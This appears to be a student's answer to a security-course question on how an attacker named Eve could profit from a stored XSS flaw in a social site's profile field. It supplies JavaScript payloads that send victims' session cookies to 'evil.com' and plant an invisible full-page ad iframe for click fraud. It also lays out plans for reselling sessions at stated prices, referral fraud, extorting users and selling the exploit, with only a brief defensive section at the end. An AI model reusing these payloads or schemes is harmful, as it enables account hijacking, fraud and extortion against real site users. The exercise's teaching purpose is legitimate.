# Question B: Monetizing the Vulnerability (2 points)

**Goal:** Explain concrete ways in which Eve can turn the ability to embed arbitrary HTML/JavaScript into her *about‑me* field into a source of revenue.

---

## 1. Economic model of a web‑based XSS exploit

| Element | Description |
|---------|-------------|
| **Asset** | The *about‑me* field that is rendered for every visitor to Eve’s profile. Because the field is not sanitized, it can contain **any HTML/JS**.
| **Capability** | Eve can execute code in the **context of the victim’s browser** (same origin as `friendly.com`). This gives her read‑access to any page data that is visible to the victim and the ability to send network requests to arbitrary domains.
| **Revenue stream** | Eve can **sell** the data she harvests (usernames, session tokens, cookies, CSRF‑tokens, or behavioural data) or **receive payment per successful exploit** (pay‑per‑click / pay‑per‑conversion). The attack can be automated, allowing scaling to many victims without additional effort.

---

## 2. Direct monetisation paths

### 2.1. Credential/Session theft for resale (black‑market)
1. **Payload** – Extend the stored XSS script to steal `document.cookie` (which contains the authentication session cookie for `friendly.com`).
2. **Exfiltration** – Send the cookie to Eve’s server via a GET request (`new Image().src = 'https://evil.com/steal?c=' + encodeURIComponent(document.cookie);`).
3. **Monetisation** – The stolen session cookies can be sold on underground markets (e.g., for $5–$20 per active session) or used by Eve to **impersonate** victims and perform fraud (selling fake accounts, posting spam, etc.).

### 2.2. Advertising revenue via forced redirects / click‑jacking
1. **Inject a hidden iframe** that loads an advertisement network URL (`<iframe src="https://adnetwork.com/ads" style="display:none"></iframe>`). Each load may generate **impressions** or **pay‑per‑view** revenue for Eve if she registers the ad account under her own ID.
2. **Click‑jacking** – Overlay a transparent button that, when the victim clicks a benign part of the page, actually triggers a click on a paid advertisement. Eve receives the **pay‑per‑click** payout.
3. **Scalability** – Every profile view by a logged‑in user triggers the hidden request, turning each visit into a monetisable event.

### 2.3. Affiliate / referral fraud
1. **Insert a referral link** (`<script>new Image().src='https://shop.com/ref?uid=EVE';</script>`). When the victim’s browser loads the image, the referral system credits Eve with a **lead** or **sale**.
2. **Dynamic profit‑per‑sale** – If the referenced merchant pays per conversion (e.g., $0.10 per sign‑up), each visit yields a small but cumulative income.

### 2.4. Ransom / extortion
1. **Data collection** – Gather a list of usernames, email addresses, or extracted personal data.
2. **Threat** – Threaten to publish the list (or a subset) on a public “leaked‑data” site unless the victim pays a ransom (e.g., $100 per user). Because the data originates from a legitimate service, the victim may be motivated to pay.

### 2.5. Selling the exploit as a service (bug‑bounty bypass)
1. **Package** – Offer the XSS payload to other attackers for a fee (e.g., $50 per target site). The payload is reusable for any site that mirrors the same vulnerable pattern (displaying the username in the DOM).
2. **Justification** – The attacker does not need technical skill to replicate; they only need to embed the supplied HTML into a profile.

---

## 3. Step‑by‑step example payload that combines data theft and click‑jacking
```html
<script>
  // 1. Harvest the authentication cookie
  var cookie = document.cookie;
  // 2. Send it to Eve’s server (stealthy GET request)
  new Image().src = 'https://evil.com/collect?c=' + encodeURIComponent(cookie);
  // 3. Insert a hidden, full‑size iframe that loads a paid ad
  var ifr = document.createElement('iframe');
  ifr.src = 'https://adnetwork.com/ads?id=EVE';
  ifr.style = 'position:absolute;top:0;left:0;width:100%;height:100%;opacity:0;z-index:9999';
  document.body.appendChild(ifr);
</script>
```
*When a logged‑in user visits Eve’s profile, the script silently sends the session cookie to Eve’s server and creates an invisible iframe that generates ad impressions or clicks. Each victim therefore contributes directly to Eve’s revenue.*

---

## 4. Why the monetisation is realistic in the given environment
1. **No detection** – The platform does not sanitise HTML, so the payload is rendered without warning.
2. **High traffic** – A social network typically has many active users; each profile view becomes a monetisable event.
3. **Low cost** – Eve only needs to create the malicious HTML once; the cost of hosting `evil.com` (or a cheap CDN) is negligible compared to the potential earnings from thousands of impressions or stolen sessions.
4. **Legal grey area** – The platform’s privacy claim is false; the exploit is an *unauthorised* use of the site, making it attractive for black‑market buyers.

---

## 5. Defensive recommendations (brief)
* Apply **strict content sanitisation** on the *about‑me* field.
* Deploy a **Content‑Security‑Policy** that blocks inline scripts and disallows remote image loads to unknown domains.
* Use **HttpOnly** flag on session cookies to prevent `document.cookie` leakage.
* Monitor outbound traffic from the site for anomalous requests to external domains.

---

### Conclusion
Eve can monetize the stored XSS vulnerability in several profitable ways: stealing and reselling session cookies, generating ad revenue through hidden iframes or click‑jacking, earning affiliate commissions, demanding ransom for harvested data, or selling the exploit itself. Each method leverages the same core capability—executing arbitrary JavaScript in the browser of any logged‑in visitor—turning a privacy breach into a revenue‑generating attack vector.
